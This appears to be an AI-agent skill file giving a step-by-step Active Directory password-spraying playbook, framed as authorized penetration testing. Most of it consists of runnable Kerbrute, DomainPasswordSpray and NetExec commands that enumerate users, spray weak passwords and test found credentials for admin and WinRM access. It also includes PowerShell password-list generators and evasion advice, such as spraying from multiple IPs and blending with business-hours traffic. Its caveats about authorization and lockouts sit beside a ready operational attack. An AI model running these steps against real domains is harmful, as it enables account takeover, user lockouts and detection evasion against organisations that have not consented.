---
name: ad-spray
description: >
  Active Directory password spraying for authorized penetration testing using Kerbrute and
  DomainPasswordSpray. Use when: (1) Testing password policy compliance, (2) Identifying weak
  passwords in the domain, (3) Validating common passwords against user lists, (4) Testing
  seasonal password patterns, (5) Credential validation during internal assessments.
version: 1.0.0
maintainer: Forgeborn
category: offsec
tags: [active-directory, password-spraying, kerbrute, credential-testing, internal-pentest]
frameworks: [MITRE-ATT&CK, PTES]
dependencies:
  packages: [kerbrute, DomainPasswordSpray.ps1]
  tools: []
references:
  - https://github.com/ropnop/kerbrute
  - https://github.com/dafthack/DomainPasswordSpray
  - https://attack.mitre.org/techniques/T1110/003/
---

# Active Directory Password Spraying

## Overview

Password spraying tests a single password (or small set of passwords) against many accounts, avoiding account lockouts while identifying users with weak passwords. This skill covers Kerbrute (external/Kerberos-based) and DomainPasswordSpray.ps1 (domain-joined/LDAP-based) approaches.

**CRITICAL**: Password spraying can lock out accounts and trigger security alerts. ALWAYS:
1. Have written authorization
2. Know the lockout policy BEFORE spraying
3. Stay well under lockout thresholds
4. Coordinate with client's security team

## Quick Start

```powershell
# Kerbrute - Single password against user list
kerbrute passwordspray --dc dc01.domain.local -d domain.local users.txt 'Summer2024!'

# DomainPasswordSpray - Domain-joined machine
Import-Module .\tools\DomainPasswordSpray\DomainPasswordSpray.ps1
Invoke-DomainPasswordSpray -Password 'Summer2024!'
```

## Tools

### Kerbrute

- Works externally (no domain join required)
- Uses Kerberos pre-authentication
- Very fast
- Doesn't trigger traditional login events (4624/4625)
- Triggers Kerberos events (4768, 4771)

### DomainPasswordSpray.ps1

- Requires domain-joined machine
- Uses LDAP authentication
- Auto-discovers users and lockout policy
- Can exclude locked/disabled accounts
- Triggers standard login events

## Core Workflow

### Password Spraying Workflow

Progress:
[ ] 1. Verify authorization and scope
[ ] 2. Discover lockout policy
[ ] 3. Enumerate valid users
[ ] 4. Build targeted password list
[ ] 5. Calculate safe spray interval
[ ] 6. Execute spray with appropriate delays
[ ] 7. Validate successful credentials
[ ] 8. Document findings

### 1. Authorization & Lockout Policy

**MANDATORY FIRST STEP - Get lockout policy:**

```powershell
# From domain-joined machine
net accounts /domain

# Or via PowerShell
Get-ADDefaultDomainPasswordPolicy

# Via NetExec
nxc smb dc01.domain.local -u 'user' -p 'password' --pass-pol
```

**Key values:**
- **Lockout threshold**: Number of failed attempts before lockout (e.g., 5)
- **Lockout observation window**: Time window for counting failures (e.g., 30 mins)
- **Lockout duration**: How long account stays locked (e.g., 30 mins)

**Safe spray calculation:**
```
If threshold = 5 and window = 30 mins:
  Spray MAX 3 passwords per 30 minutes (stay 40% under threshold)
  Wait 35 minutes between sprays (exceed window by 5 mins)
```

### 2. User Enumeration

Before spraying, get valid users:

```powershell
# Kerbrute user enumeration
kerbrute userenum --dc dc01.domain.local -d domain.local wordlists/usernames/names.txt -o valid_users.txt

# From authenticated session
nxc ldap dc01.domain.local -u 'user' -p 'password' --users > all_users.txt
```

### 3. Password Selection

**High-value passwords to try:**

```
# Seasonal patterns
Spring2024!
Summer2024!
Fall2024!
Winter2024!

# Company-specific
<CompanyName>2024!
<CompanyName>123
Welcome2024!

# Common weak passwords
Password1
Password123
P@ssw0rd
Welcome1
Changeme1
```

**Build custom list based on:**
- Company name variations
- Current season + year
- Local sports teams
- Company anniversaries
- Common keyboard patterns

### 4. Kerbrute Spraying

**Single password spray:**

```powershell
kerbrute passwordspray --dc dc01.domain.local -d domain.local valid_users.txt 'Summer2024!'
```

**With output file:**

```powershell
kerbrute passwordspray --dc dc01.domain.local -d domain.local valid_users.txt 'Summer2024!' -o spray_results.txt
```

**Multiple DCs for load distribution:**

```powershell
kerbrute passwordspray --dc dc01.domain.local,dc02.domain.local -d domain.local users.txt 'Summer2024!'
```

### 5. DomainPasswordSpray

**Basic spray (auto-discovers users):**

```powershell
Import-Module .\tools\DomainPasswordSpray\DomainPasswordSpray.ps1

# Spray single password
Invoke-DomainPasswordSpray -Password 'Summer2024!'

# Spray password list with delays
Invoke-DomainPasswordSpray -PasswordList .\passwords.txt -OutFile spray_results.txt
```

**Targeted spray:**

```powershell
# Specific user list
Invoke-DomainPasswordSpray -UserList .\valid_users.txt -Password 'Summer2024!'

# Specific OU
Invoke-DomainPasswordSpray -Password 'Summer2024!' -Domain "OU=Sales,DC=domain,DC=local"
```

**Safe spray with auto-fuzz:**

```powershell
# Auto-observes lockout policy, adds delays
Invoke-DomainPasswordSpray -Password 'Summer2024!' -Force -Fudge 10
```

### 6. Post-Spray Validation

After finding valid credentials:

```powershell
# Validate credentials work
nxc smb dc01.domain.local -u 'founduser' -p 'Summer2024!'

# Check admin rights
nxc smb 192.168.1.0/24 -u 'founduser' -p 'Summer2024!' --local-auth

# Test WinRM access
nxc winrm dc01.domain.local -u 'founduser' -p 'Summer2024!'
```

## Common Patterns

### Pattern 1: External Assessment (No Domain Access)

```powershell
# Step 1: Build username list from OSINT
# LinkedIn, company website, email formats

# Step 2: Validate usernames via Kerberos
kerbrute userenum --dc dc01.domain.local -d domain.local osint_users.txt -o valid_users.txt

# Step 3: Get password policy (if possible via SMB null session)
nxc smb dc01.domain.local -u '' -p '' --pass-pol

# Step 4: Spray carefully (assume 5 attempts / 30 min if unknown)
kerbrute passwordspray --dc dc01.domain.local -d domain.local valid_users.txt 'Summer2024!'

# WAIT 35+ MINUTES

kerbrute passwordspray --dc dc01.domain.local -d domain.local valid_users.txt 'Welcome2024!'
```

### Pattern 2: Internal Assessment (Domain Joined)

```powershell
# Step 1: Get password policy
net accounts /domain

# Step 2: Auto-spray with DomainPasswordSpray
Import-Module .\DomainPasswordSpray.ps1

# Respects lockout policy automatically
Invoke-DomainPasswordSpray -Password 'Summer2024!' -OutFile results.txt

# Step 3: Review results
Get-Content results.txt
```

### Pattern 3: Targeted High-Value Spray

```powershell
# Focus on likely weak accounts
# - New employees (often use default passwords)
# - Service accounts (often never changed)
# - Shared mailboxes

# Extract service accounts
nxc ldap dc01 -u 'user' -p 'pass' --users | grep -i "svc\|service\|admin" > service_accounts.txt

# Spray with service account passwords
kerbrute passwordspray --dc dc01.domain.local -d domain.local service_accounts.txt 'ServiceAccount1!'
```

## Password List Generation

### Seasonal Passwords

```powershell
# Generate seasonal passwords
$seasons = @("Spring", "Summer", "Fall", "Winter", "Autumn")
$years = @("2023", "2024", "2025")
$suffixes = @("!", "1", "123", "@", "#")

foreach ($season in $seasons) {
    foreach ($year in $years) {
        foreach ($suffix in $suffixes) {
            "$season$year$suffix"
        }
    }
}
```

### Company-Specific

```powershell
# Replace COMPANY with actual company name
$bases = @("COMPANY", "Company", "company")
$years = @("2023", "2024", "2025")
$suffixes = @("!", "1", "123", "@1", "#1")

foreach ($base in $bases) {
    foreach ($year in $years) {
        foreach ($suffix in $suffixes) {
            "$base$year$suffix"
        }
    }
}
```

## Security Considerations

### Account Lockout Risks

**BEFORE SPRAYING:**
1. Get lockout policy (threshold, window, duration)
2. Calculate safe spray rate
3. Never spray more than 50% of lockout threshold
4. Add buffer time between sprays

**LOCKOUT RECOVERY:**
If you lock accounts:
1. STOP immediately
2. Notify client
3. Document which accounts
4. Wait for auto-unlock or have admin unlock

### Detection

Password spraying triggers:
- **4768**: Kerberos TGT request
- **4771**: Kerberos pre-auth failure
- **4625**: Logon failure (LDAP method)
- **Multiple failures from single source IP**

### OPSEC Tips

- Spray from multiple source IPs if possible
- Spray during business hours (blend with normal auth)
- Use realistic timing (not 1000 attempts/second)
- Target specific user groups rather than entire domain

### Compliance

- **MITRE ATT&CK**: T1110.003 (Password Spraying)
- **PTES**: Password Cracking / Privilege Escalation
- **NIST SP 800-63B**: Tests password policy effectiveness

## Troubleshooting

### "Clock skew too great"
Kerberos is time-sensitive. Sync your clock:
```powershell
w32tm /resync /force
```

### "KDC_ERR_CLIENT_REVOKED"
Account is disabled or locked. Skip this user.

### "KDC_ERR_KEY_EXPIRED"
Password expired. Note this - user needs to change password.

### No results but users valid
- Check domain name format (FQDN vs NetBIOS)
- Verify DC is reachable
- Check if password policy is blocking (complexity)

## References

- [Kerbrute GitHub](https://github.com/ropnop/kerbrute)
- [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray)
- [MITRE ATT&CK: Password Spraying](https://attack.mitre.org/techniques/T1110/003/)
- [Password Spraying Best Practices](https://www.blackhillsinfosec.com/how-to-password-spray/)
